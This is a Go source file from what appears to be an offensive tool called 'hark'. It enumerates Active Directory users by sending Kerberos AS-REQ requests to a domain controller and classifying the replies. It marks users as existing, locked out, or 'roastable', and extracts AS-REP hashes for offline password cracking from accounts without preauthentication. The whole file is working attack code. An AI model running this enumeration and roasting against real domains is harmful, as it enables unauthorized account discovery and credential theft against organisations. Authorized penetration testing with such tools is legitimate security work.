package enum

import (
	"time"

	"github.com/fecailabs/hark/internal/engine"
	"github.com/fecailabs/hark/internal/kdc"
	"github.com/fecailabs/hark/internal/krb"
)

type Options struct {
	Address     string
	Realm       string
	Users       []string
	ETypes      []int
	Timeout     time.Duration
	Concurrency int
	Delay       time.Duration
}

type Outcome struct {
	User      string
	Exists    bool
	Roastable bool
	Locked    bool
	Code      int
	Hash      string
	Err       error
}

func Run(o Options, handle func(Outcome)) {
	engine.Run(o.Users, o.Concurrency, o.Delay, func(user string) {
		handle(attempt(o, user))
	})
}

func attempt(o Options, user string) Outcome {
	req := krb.ASReq{
		Realm:    o.Realm,
		Username: user,
		ETypes:   o.ETypes,
		Nonce:    engine.Nonce(),
	}
	resp, err := kdc.Send(o.Address, o.Timeout, req.Encode())
	if err != nil {
		return Outcome{User: user, Err: err}
	}
	reply, err := krb.ParseReply(resp)
	if err != nil {
		return Outcome{User: user, Err: err}
	}
	return classify(user, o.Realm, reply)
}

func classify(user, realm string, reply krb.Reply) Outcome {
	out := Outcome{User: user}
	if reply.IsASRep {
		out.Exists = true
		out.Roastable = true
		out.Hash = asrepHash(user, realm, reply.EType, reply.Cipher)
		return out
	}
	out.Code = reply.ErrorCode
	switch reply.ErrorCode {
	case krb.ErrPreAuthRequired, krb.ErrPreAuthFailed:
		out.Exists = true
	case krb.ErrClientRevoked:
		out.Exists = true
		out.Locked = true
	}
	return out
}
